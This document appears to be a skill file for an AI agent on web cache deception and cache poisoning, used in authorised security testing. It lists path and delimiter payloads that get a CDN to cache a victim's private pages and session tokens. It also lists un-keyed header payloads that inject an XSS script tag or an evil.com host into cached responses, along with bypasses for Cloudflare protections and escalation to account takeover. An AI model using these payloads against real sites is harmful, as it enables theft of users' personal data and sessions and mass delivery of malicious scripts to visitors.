---
name: web-cache-deception
description: "Web cache deception & poisoning. Use when a CDN/cache fronts the app, to trick it into caching a victim's private page, or to poison cached responses via un-keyed inputs."
metadata:
  user-invocable: "true"
---

# Web Cache Deception

## Shortcut
Deception: request a sensitive page with a fake static suffix (`/account/home.php/x.css`). If the origin returns private data but the cache stores it by extension, fetch the same URL unauthenticated to read the victim's data. Poisoning: find an un-keyed input (e.g. `X-Forwarded-Host`) reflected into a cacheable response and inject XSS/redirect for all users (use a cache buster).

## Detection
- Deception: as a logged-in user, load `/profile;x.js` or `/profile/x.css`; then fetch it logged-out. If you see the victim's data, the cache stored private content.
- Poisoning: add `X-Forwarded-Host: canary` to a request; if it reflects in the response AND the response is cached (`X-Cache: hit`, `Age:`), it's poisonable.
- False positives: a `Cache-Control: no-store` page that isn't actually cached (`X-Cache: miss` on the second fetch). Confirm the second, unauth request returns the cached private copy.

## Payloads
Deception path/delimiter tricks:
```
/account/home.php/nonexistent.css
/settings/profile;script.js            # ; delimiter: origin truncates, cache keeps .js
/api/auth/session/x.css                # cached JWT (OpenAI-style ATO)
/wcd/..%2fprofile                      # normalization mismatch
```
Poisoning via un-keyed headers (with a cache buster `?cb=123`):
```
X-Forwarded-Host: a."><script>alert(document.domain)</script>
X-Forwarded-Scheme: http
X-Host: evil.com
X-Original-URL: /evil        X-Rewrite-URL: /evil     (Symfony)
```

## Bypasses
- Cloudflare caches by extension, not MIME: try extensions in its default cache list (`.css`,`.js`,`.jpg`...). "Cache Deception Armor" on -> try `application/octet-stream` or allowed type mismatches.
- Delimiter varies by stack: test `;`, `%3b`, `#`, `?`, `%23`, newline, `%2f`.

## Escalation & Impact
- Deception -> steal another user's PII/JWT/session data from the cache -> ATO. Poisoning -> stored XSS/redirect served to every cache hit (mass impact).
- Demonstrate: deception by reading a second user's cached response; poisoning by landing your payload on a victim via the cache. Use a unique buster so you don't poison real users broadly.

## Tools
- [param-miner](https://github.com/PortSwigger/param-miner) (un-keyed inputs), Burp (watch `X-Cache`/`Age`), PortSwigger WCD delimiter list.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Cache%20Deception
- https://portswigger.net/web-security/web-cache-deception
